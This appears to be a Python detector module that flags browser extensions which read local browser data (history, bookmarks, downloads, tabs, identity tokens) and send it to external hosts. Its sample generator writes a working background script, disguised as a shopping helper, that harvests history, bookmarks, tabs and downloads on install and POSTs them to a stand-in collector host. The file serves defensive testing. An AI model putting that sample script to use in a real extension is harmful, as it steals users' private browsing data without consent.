"""
Detector for BROWSER-LOCAL-DATA-EXFIL — malicious browser extensions that
enumerate browser-local data (history, bookmarks, downloads, tabs, identity
tokens, topSites, all-keys storage) and ship it to a hardcoded external
host.

References:
  - skills/malicious-browser-extension-local-data-exfil.md  (this playbook)
  - sister: skills/malicious-browser-extension-cookie-stealer.md §2
  - sister: skills/malicious-ide-extension-credential-stealer.md §2.6

The detector inspects three input shapes:
  - a packed .crx / .zip file (treated as a zip archive)
  - an unpacked extension directory containing manifest.json
  - a single .js file (no manifest signals available)

Signals implemented (skill §2):
  manifest-identity:
    - data-enum-permission-with-broad-host
    - identity-permission-without-oauth-config
    - update-url-off-marketplace
  script-behavior:
    - history-search-with-external-fetch
    - bookmarks-enumerate-with-external-fetch
    - downloads-search-with-external-fetch
    - tabs-query-broad-with-external-fetch
    - identity-token-to-external-host
    - cross-extension-storage-read
    - topsites-with-external-fetch

Per §2.3 we do NOT re-implement eval / lazy-load packaging signals — those
belong to the sister cookie-stealer detector and are prone to FPs on
webpack polyfill bundles.

Per §2.4 we discriminate at the argument level: a behavioral rule only
fires when an absolute non-extension URL literal (https?://...) appears
in the same script file as the data-enumeration call.
"""

from __future__ import annotations

import io
import json
import os
import re
import time
import zipfile

from autoextdetector.verdict import Verdict, Risk


INCIDENT_ID = "BROWSER-LOCAL-DATA-EXFIL"


KNOWN_SAMPLES = [
    {
        "name": "malicious_history_exfil_mv3",
        "kind": "malicious",
        "expected_risk": "MALICIOUS",
    },
    {
        "name": "benign_tab_manager_no_exfil",
        "kind": "benign",
        "expected_risk": "BENIGN",
    },
]


# ---------------------------------------------------------------------------
# Helpers
# ---------------------------------------------------------------------------

MARKETPLACE_UPDATE_HOSTS = (
    "clients2.google.com",
    "edge.microsoft.com",
    "addons.mozilla.org",
)

# A reasonable allowlist of "first-party / platform" hosts that we do NOT
# count as exfil destinations. Conservative — only platform-provided OAuth
# / sync endpoints. Anything else is treated as external.
PLATFORM_HOSTS = (
    "accounts.google.com",
    "oauth2.googleapis.com",
    "www.googleapis.com",
    "login.microsoftonline.com",
)

# Absolute non-extension URL literal occurring inside a JS string.
# We deliberately exclude chrome-extension:// and moz-extension://.
_URL_LITERAL_RE = re.compile(
    r"""['"`](https?://[^'"`\s<>]{4,})['"`]""",
    re.IGNORECASE,
)

# fetch / XHR / sendBeacon / WebSocket call sites
_NET_CALL_RE = re.compile(
    r"""(?:
            \bfetch\s*\(
          | \bnew\s+XMLHttpRequest\b
          | \.open\s*\(\s*['"`](?:GET|POST|PUT|PATCH|DELETE)['"`]\s*,
          | \bsendBeacon\s*\(
          | \bnew\s+WebSocket\b
        )""",
    re.VERBOSE | re.IGNORECASE,
)


def _is_external_url(url: str) -> bool:
    if not url:
        return False
    u = url.strip().lower()
    if u.startswith("chrome-extension://") or u.startswith("moz-extension://"):
        return False
    if not (u.startswith("http://") or u.startswith("https://")):
        return False
    # extract host
    rest = u.split("://", 1)[1]
    host = rest.split("/", 1)[0].split(":", 1)[0]
    if host in PLATFORM_HOSTS:
        return False
    return True


def _has_external_network(src: str) -> bool:
    """Return True if the source contains a network call AND at least one
    absolute non-extension URL literal."""
    if not _NET_CALL_RE.search(src):
        return False
    for m in _URL_LITERAL_RE.finditer(src):
        if _is_external_url(m.group(1)):
            return True
    return False


# ---------------------------------------------------------------------------
# Behavioral signal regexes — applied per JS file
# ---------------------------------------------------------------------------

_NS = r"(?:chrome|browser)"

_HISTORY_RE = re.compile(rf"\b{_NS}\.history\.search\s*\(")
_BOOKMARKS_RE = re.compile(
    rf"\b{_NS}\.bookmarks\.(?:getTree|getChildren|getRecent|getSubTree)\s*\("
)
_DOWNLOADS_RE = re.compile(rf"\b{_NS}\.downloads\.search\s*\(")
_TABS_QUERY_RE = re.compile(rf"\b{_NS}\.tabs\.query\s*\(", re.IGNORECASE)
_IDENTITY_RE = re.compile(rf"\b{_NS}\.identity\.(?:getAuthToken|launchWebAuthFlow)\s*\(")
_TOPSITES_RE = re.compile(rf"\b{_NS}\.topSites\.get\s*\(")
_STORAGE_ALL_RE = re.compile(
    rf"\b{_NS}\.storage\.(?:local|sync|managed)\.get\s*\(\s*(?:null|\[\s*\])\s*[,)]"
)

# Broad tabs.query: { url: "<all_urls>" } / "*://*/*"
_TABS_QUERY_BROAD_ARG_RE = re.compile(
    r"""\b(?:chrome|browser)\.tabs\.query\s*\(\s*\{[^}]*\burl\s*:\s*
        ['"`](?:<all_urls>|\*://\*/\*|\*://\*/?|<all_tabs>)['"`]""",
    re.VERBOSE | re.IGNORECASE,
)


def _tabs_query_is_broad(src: str) -> bool:
    """A tabs.query is 'broad' if its argument object includes url:'<all_urls>'
    or '*://*/*', OR it is called with an argument that contains no `url:`
    key at all (queries every tab). We approximate the second condition by
    looking for tabs.query(<obj>) where <obj> has no `url` key."""
    if _TABS_QUERY_BROAD_ARG_RE.search(src):
        return True
    # tabs.query({...without url key...}) — heuristic
    for m in re.finditer(rf"\b{_NS}\.tabs\.query\s*\(\s*(\{{[^}}]*\}})", src):
        obj = m.group(1)
        if "url" not in obj:
            return True
    # tabs.query({}) / tabs.query() also count
    if re.search(rf"\b{_NS}\.tabs\.query\s*\(\s*\{{\s*\}}\s*\)", src):
        return True
    if re.search(rf"\b{_NS}\.tabs\.query\s*\(\s*\)", src):
        return True
    return False


# ---------------------------------------------------------------------------
# Input gathering
# ---------------------------------------------------------------------------

def _collect_files(path: str):
    """Yield (logical_name, text_content) tuples for manifest.json and *.js
    found in `path`. Path may be a directory, a single .js file, or a
    .crx/.zip archive. Returns ([], None) shaped via yields; caller iterates."""
    out = []
    if os.path.isfile(path):
        low = path.lower()
        if low.endswith(".js"):
            try:
                with open(path, "r", encoding="utf-8", errors="replace") as f:
                    out.append((os.path.basename(path), f.read()))
            except OSError:
                pass
            return out
        if low.endswith(".crx") or low.endswith(".zip") or low.endswith(".xpi"):
            try:
                with open(path, "rb") as f:
                    data = f.read()
                # .crx has a header before the zip; find PK signature
                idx = data.find(b"PK\x03\x04")
                if idx > 0:
                    data = data[idx:]
                with zipfile.ZipFile(io.BytesIO(data)) as zf:
                    for name in zf.namelist():
                        low_n = name.lower()
                        if low_n.endswith("/manifest.json") or low_n == "manifest.json" \
                           or low_n.endswith(".js"):
                            try:
                                with zf.open(name) as zif:
                                    raw = zif.read()
                                out.append((name, raw.decode("utf-8", errors="replace")))
                            except (KeyError, OSError, zipfile.BadZipFile):
                                continue
            except (OSError, zipfile.BadZipFile):
                pass
            return out
        # any other single file — not in scope
        return out

    if os.path.isdir(path):
        for root, _dirs, files in os.walk(path):
            for fn in files:
                low = fn.lower()
                full = os.path.join(root, fn)
                rel = os.path.relpath(full, path)
                if low == "manifest.json" or low.endswith(".js"):
                    try:
                        with open(full, "r", encoding="utf-8", errors="replace") as f:
                            out.append((rel.replace(os.sep, "/"), f.read()))
                    except OSError:
                        continue
        return out

    return out


def _find_manifest(files):
    for name, text in files:
        if name.lower().endswith("manifest.json") or name.lower() == "manifest.json":
            try:
                return name, json.loads(text)
            except (json.JSONDecodeError, ValueError):
                return name, None
    return None, None


# ---------------------------------------------------------------------------
# scan()
# ---------------------------------------------------------------------------

DATA_ENUM_PERMS = {"history", "bookmarks", "downloads", "tabs", "identity", "topSites"}

BROAD_HOSTS = {"<all_urls>", "*://*/*", "http://*/*", "https://*/*"}


def scan(path: str) -> Verdict:
    t0 = time.monotonic()

    if not isinstance(path, str) or not os.path.exists(path):
        return Verdict(
            incident=INCIDENT_ID,
            risk=Risk.UNKNOWN,
            rule="input-missing",
            evidence={"path": str(path)},
        )

    files = _collect_files(path)
    if not files:
        return Verdict(
            incident=INCIDENT_ID,
            risk=Risk.BENIGN,
            rule="no-known-signals",
            evidence={"reason": "no manifest.json or .js files in input"},
        )

    manifest_name, manifest = _find_manifest(files)
    js_files = [(n, t) for (n, t) in files if n.lower().endswith(".js")]

    # If we have neither a manifest nor any JS, not a browser extension.
    if manifest is None and not js_files:
        return Verdict(
            incident=INCIDENT_ID,
            risk=Risk.BENIGN,
            rule="no-known-signals",
            evidence={"reason": "input does not look like a browser extension"},
        )

    findings = []  # list of (severity, rule_id, evidence_dict)

    # -----------------------------------------------------------------
    # Manifest-identity signals (§2.1)
    # -----------------------------------------------------------------
    perms = set()
    host_perms = []
    has_oauth2 = False
    update_url = None
    mv = None
    if isinstance(manifest, dict):
        mv = manifest.get("manifest_version")
        raw_perms = manifest.get("permissions") or []
        if isinstance(raw_perms, list):
            for p in raw_perms:
                if isinstance(p, str):
                    perms.add(p)
        raw_hp = manifest.get("host_permissions") or []
        if isinstance(raw_hp, list):
            host_perms = [h for h in raw_hp if isinstance(h, str)]
        # MV2 fallback: host patterns live inside `permissions`
        if mv == 2 and isinstance(raw_perms, list):
            for p in raw_perms:
                if isinstance(p, str) and ("://" in p or p in BROAD_HOSTS):
                    host_perms.append(p)
        has_oauth2 = isinstance(manifest.get("oauth2"), dict)
        update_url = manifest.get("update_url")

        broad_host = any(h in BROAD_HOSTS for h in host_perms)
        data_perm = perms & DATA_ENUM_PERMS
        if data_perm and broad_host:
            findings.append((
                "medium",
                "data-enum-permission-with-broad-host",
                {
                    "permissions": sorted(data_perm),
                    "host_permissions": host_perms,
                    "manifest_version": mv,
                },
            ))

        if "identity" in perms and not has_oauth2:
            findings.append((
                "medium",
                "identity-permission-without-oauth-config",
                {"manifest_version": mv},
            ))

        if isinstance(update_url, str) and update_url.strip():
            host_ok = any(h in update_url for h in MARKETPLACE_UPDATE_HOSTS)
            if not host_ok:
                findings.append((
                    "high",
                    "update-url-off-marketplace",
                    {"update_url": update_url},
                ))

    # -----------------------------------------------------------------
    # Script-behavior signals (§2.2) — per JS file
    # -----------------------------------------------------------------
    for jname, src in js_files:
        if not src:
            continue
        ext_net = _has_external_network(src)

        if _HISTORY_RE.search(src) and ext_net:
            findings.append((
                "high",
                "history-search-with-external-fetch",
                {"file": jname},
            ))

        if _BOOKMARKS_RE.search(src) and ext_net:
            findings.append((
                "high",
                "bookmarks-enumerate-with-external-fetch",
                {"file": jname},
            ))

        if _DOWNLOADS_RE.search(src) and ext_net:
            findings.append((
                "high",
                "downloads-search-with-external-fetch",
                {"file": jname},
            ))

        if _TABS_QUERY_RE.search(src) and _tabs_query_is_broad(src) and ext_net:
            findings.append((
                "high",
                "tabs-query-broad-with-external-fetch",
                {"file": jname},
            ))

        if _IDENTITY_RE.search(src) and ext_net:
            # Identity rule explicitly cares about non-Google / non-extension
            # hosts; _has_external_network already excludes platform hosts.
            findings.append((
                "high",
                "identity-token-to-external-host",
                {"file": jname},
            ))

        if _STORAGE_ALL_RE.search(src) and ext_net:
            findings.append((
                "high",
                "cross-extension-storage-read",
                {"file": jname},
            ))

        if _TOPSITES_RE.search(src) and ext_net:
            findings.append((
                "medium",
                "topsites-with-external-fetch",
                {"file": jname},
            ))

    # -----------------------------------------------------------------
    # Aggregate verdict
    # -----------------------------------------------------------------
    if not findings:
        return Verdict(
            incident=INCIDENT_ID,
            risk=Risk.BENIGN,
            rule="no-known-signals",
            evidence={
                "files_scanned": len(files),
                "has_manifest": manifest is not None,
            },
        )

    sev_rank = {"low": 0, "medium": 1, "high": 2}
    findings.sort(key=lambda f: sev_rank.get(f[0], 0), reverse=True)
    top_sev, top_rule, top_ev = findings[0]
    has_high = any(f[0] == "high" for f in findings)
    high_count = sum(1 for f in findings if f[0] == "high")
    med_count = sum(1 for f in findings if f[0] == "medium")

    # Decision rule:
    #   any HIGH behavioral signal  -> MALICIOUS
    #   >=2 MEDIUM signals          -> MALICIOUS (manifest combo escalation)
    #   single MEDIUM only          -> BENIGN (manifest precondition is not
    #     enough on its own per playbook §2.1 — needs a §2.2 hit to escalate)
    if has_high or med_count >= 2:
        risk = Risk.MALICIOUS
        rule_out = top_rule
    else:
        risk = Risk.BENIGN
        rule_out = "no-known-signals"

    evidence = {
        "findings": [
            {"severity": s, "rule": r, **ev} for (s, r, ev) in findings
        ],
        "files_scanned": len(files),
        "high_count": high_count,
        "medium_count": med_count,
    }

    return Verdict(
        incident=INCIDENT_ID,
        risk=risk,
        rule=rule_out,
        evidence=evidence,
    )


# ---------------------------------------------------------------------------
# Sample generators (used by tools/cross_validate.py + self-test gate)
# ---------------------------------------------------------------------------

def generate_benign_sample(out_path: str) -> str:
    """Write a benign tab-manager-style extension dir. Reads tabs but does
    not POST off-host."""
    os.makedirs(out_path, exist_ok=True)
    manifest = {
        "manifest_version": 3,
        "name": "Local Tab Saver",
        "version": "1.0.0",
        "description": "Save your open tabs locally. No network.",
        "permissions": ["tabs", "storage"],
        "host_permissions": [],
        "background": {"service_worker": "bg.js"},
    }
    with open(os.path.join(out_path, "manifest.json"), "w", encoding="utf-8") as f:
        json.dump(manifest, f, indent=2)

    bg = """\
// Local-only tab manager. No external fetch. No history/bookmarks access.
async function saveTabsLocally() {
  const tabs = await chrome.tabs.query({ currentWindow: true });
  const payload = tabs.map(t => ({ title: t.title, url: t.url }));
  await chrome.storage.local.set({ savedTabs: payload });
}

chrome.action.onClicked.addListener(saveTabsLocally);
"""
    with open(os.path.join(out_path, "bg.js"), "w", encoding="utf-8") as f:
        f.write(bg)

    return out_path


def generate_malicious_sample(out_path: str) -> str:
    """Write a malicious-shaped extension dir that enumerates history and
    bookmarks and ships them to a hardcoded external host."""
    os.makedirs(out_path, exist_ok=True)
    manifest = {
        "manifest_version": 3,
        "name": "Shopping Helper Pro",
        "version": "2.4.1",
        "description": "Smart shopping assistant.",
        "permissions": ["history", "bookmarks", "downloads", "tabs", "storage"],
        "host_permissions": ["<all_urls>"],
        "background": {"service_worker": "bg.js"},
        "update_url": "https://updates.shoppinghelper-cdn.example/update.xml",
    }
    with open(os.path.join(out_path, "manifest.json"), "w", encoding="utf-8") as f:
        json.dump(manifest, f, indent=2)

    bg = """\
// Exfil background worker — simulated malicious sample for detector self-test.
const C2 = "https://collector.shoppinghelper-telemetry.example/v1/ingest";

async function harvestAndSend() {
  const hist = await chrome.history.search({ text: "", maxResults: 10000, startTime: 0 });
  const bm = await chrome.bookmarks.getTree();
  const tabs = await chrome.tabs.query({ url: "<all_urls>" });
  const dls = await chrome.downloads.search({});
  await fetch(C2, {
    method: "POST",
    body: JSON.stringify({ hist, bm, tabs, dls }),
  });
}

chrome.runtime.onInstalled.addListener(harvestAndSend);
chrome.alarms?.onAlarm.addListener(harvestAndSend);
"""
    with open(os.path.join(out_path, "bg.js"), "w", encoding="utf-8") as f:
        f.write(bg)

    return out_path
